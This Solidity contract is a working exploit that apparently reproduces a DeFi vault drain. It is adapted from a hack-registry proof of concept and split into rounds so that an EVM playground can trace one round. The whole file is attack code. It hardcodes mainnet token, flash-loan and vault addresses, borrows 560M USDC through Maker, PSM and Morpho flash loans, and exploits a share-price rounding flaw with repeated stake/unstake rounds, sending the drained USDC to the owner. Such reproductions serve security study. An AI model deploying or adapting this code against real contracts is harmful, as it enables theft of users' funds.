// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

// Cheatcode-free, self-contained reproduction of the DAD USDC drain, adapted from the registry PoC's
// DadUSDCAttack (evm-hack-registry-dec/2026-12-DadUSDC_exp/test/DadUSDC_exp.sol). The ONLY change from
// that contract is that the 46-round flash-loan loop is parameterized: `runRounds(n)` takes a fresh
// Maker/PSM/Morpho flash loan and runs exactly `n` stake-then-unstake rounds, then forwards the drained
// USDC to the owner. This lets the EVM Playground record just ONE representative round opcode-by-opcode
// while the 1,688 preparation stakes AND the first 45 rounds run UNRECORDED (as setup) — every step still
// executes, so the final profit is the full 4,393.205732 USDC. All price/share/round math (_preparationPlan,
// _nextAmounts) is copied verbatim; splitting 45 + 1 rounds across two flash loans is state-equivalent to
// one 46-round loan (each round's amounts depend only on the live vault state and the fixed 560M capital).

interface IDadUSDC {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IDadVault {
    function stake(uint256 amount) external returns (uint256 shares);
    function unstake(uint256 amount) external returns (uint256 received);
    function totalDeposit() external view returns (uint256);
    function stableCoinPrice() external view returns (uint256);
}

interface IDadDssFlash {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
}

interface IDadLitePsm {
    function buyGem(address usr, uint256 gemAmt) external returns (uint256 daiInWad);
    function sellGem(address usr, uint256 gemAmt) external returns (uint256 daiOutWad);
}

interface IDadMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IDadUniswapV2Router {
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
}

contract DadUSDCDrain {
    IDadUSDC constant USDC = IDadUSDC(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IDadUSDC constant DAI = IDadUSDC(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IDadUSDC constant SHARE = IDadUSDC(0xf2ed604E0AC3a52b81EEA7327F2196eC9474BF29);
    IDadVault constant VAULT = IDadVault(0xE3a6c116BeE3aA23431dBE35d9182338cA4e6bfc);
    IDadDssFlash constant DSS_FLASH = IDadDssFlash(0x60744434d6339a6B27d73d9Eda62b6F66a0a04FA);
    IDadLitePsm constant PSM = IDadLitePsm(0xf6e72Db5454dd049d0788e411b06CfAF16853042);
    IDadMorpho constant MORPHO = IDadMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IDadUniswapV2Router constant ROUTER = IDadUniswapV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    uint256 constant ONE = 1e6; // 10 ** USDC decimals, the precision of stableCoinPrice()
    uint256 constant DAI_LOAN = 500_000_000e18; // the ceiling of Maker's flash mint
    uint256 constant MORPHO_LOAN = 60_000_000e6;

    address immutable owner = msg.sender;
    uint256 public preparationStakes;
    uint256 private pendingRounds; // how many rounds the current flash loan should run

    receive() external payable {}

    // The preparation costs a few cents, paid out of the attacker's own pocket.
    function buyPreparationMoney() external payable {
        (uint256 amount, uint256 count) = _preparationPlan();
        address[] memory path = new address[](2);
        path[0] = WETH;
        path[1] = address(USDC);
        ROUTER.swapETHForExactTokens{value: msg.value}(amount * count, path, address(this), block.timestamp);
        USDC.approve(address(VAULT), type(uint256).max);
    }

    // Returns false when there is nothing left to prepare.
    function prepare(uint256 maxStakes) external returns (bool) {
        (uint256 amount, uint256 count) = _preparationPlan();
        if (count == 0) return false;
        if (count > maxStakes) count = maxStakes;
        for (uint256 i = 0; i < count; i++) {
            VAULT.stake(amount);
        }
        preparationStakes += count;
        return true;
    }

    // Among the stakes of up to 100 units, take the one that loses the largest fraction of a share to rounding.
    function _preparationPlan() internal view returns (uint256 amount, uint256 count) {
        uint256 scaledSupply = SHARE.totalSupply() * ONE;
        uint256 price = scaledSupply / VAULT.totalDeposit();
        uint256 largestFrac;
        for (uint256 a = 1; a <= 100; a++) {
            uint256 frac = a * price % ONE;
            if (frac > largestFrac) (amount, largestFrac) = (a, frac);
        }
        count = scaledSupply % VAULT.totalDeposit() / largestFrac;
    }

    // Take a fresh 560M USDC flash loan (Maker 500M DAI -> PSM -> Morpho 60M USDC) and run exactly
    // `rounds` stake-then-unstake rounds, then forward the drained USDC to the owner. Called with a
    // large `rounds` for the unrecorded warm-up and with 1 for the single recorded round.
    function runRounds(uint256 rounds) external {
        pendingRounds = rounds;
        DSS_FLASH.flashLoan(address(this), address(DAI), DAI_LOAN, "");
        USDC.transfer(owner, USDC.balanceOf(address(this)));
    }

    // Maker flash mint callback
    function onFlashLoan(address, address, uint256 amount, uint256, bytes calldata) external returns (bytes32) {
        uint256 usdcFromPsm = amount / 1e12;
        DAI.approve(address(PSM), amount);
        PSM.buyGem(address(this), usdcFromPsm);

        MORPHO.flashLoan(address(USDC), MORPHO_LOAN, "");

        USDC.approve(address(PSM), usdcFromPsm);
        PSM.sellGem(address(this), usdcFromPsm);
        DAI.approve(address(DSS_FLASH), amount);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    // Morpho flash loan callback
    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        uint256 capital = USDC.balanceOf(address(this));
        uint256 rounds = pendingRounds;
        for (uint256 i = 0; i < rounds; i++) {
            (uint256 stakeAmount, uint256 unstakeAmount) = _nextAmounts(capital);
            VAULT.stake(stakeAmount);
            // The price is now one lower, so the shares just minted are worth more USDC than they cost.
            VAULT.unstake(unstakeAmount);
        }
        USDC.approve(address(MORPHO), assets);
    }

    // Finds the amounts of one round. With k the current price, the round has to
    //   (a) lose a larger fraction than the current remainder, so that the price becomes k - 1,
    //   (b) burn exactly the shares it minted,
    //   (c) leave a remainder below 1e6 behind, so that (a) is possible again in the next round.
    function _nextAmounts(uint256 capital) internal view returns (uint256 stakeAmount, uint256 unstakeAmount) {
        uint256 scaledSupply = SHARE.totalSupply() * ONE;
        uint256 deposit = VAULT.totalDeposit();
        uint256 k = scaledSupply / deposit;
        uint256 rem = scaledSupply % deposit;

        // (c) A deposit of scaledSupply / nextK leaves the remainder scaledSupply % nextK. Start from the largest gain
        // the capital allows and step down until that remainder is small enough.
        uint256 maxGain = (capital - ONE) / (k - 1);
        uint256 nextK = scaledSupply / (deposit - maxGain);
        while (scaledSupply % nextK >= 990_000) {
            nextK--;
        }
        uint256 gain = deposit - scaledSupply / nextK;

        // (a) and (b) The gain needs a stake of gain * (k - 1), plus the few units that give a suitable fraction.
        uint256 base = gain * (k - 1);
        stakeAmount = base;
        uint256 frac = stakeAmount * k % ONE;
        while (frac <= rem || frac < stakeAmount - base) {
            stakeAmount++;
            frac = stakeAmount * k % ONE;
        }
        unstakeAmount = stakeAmount + gain;
    }
}
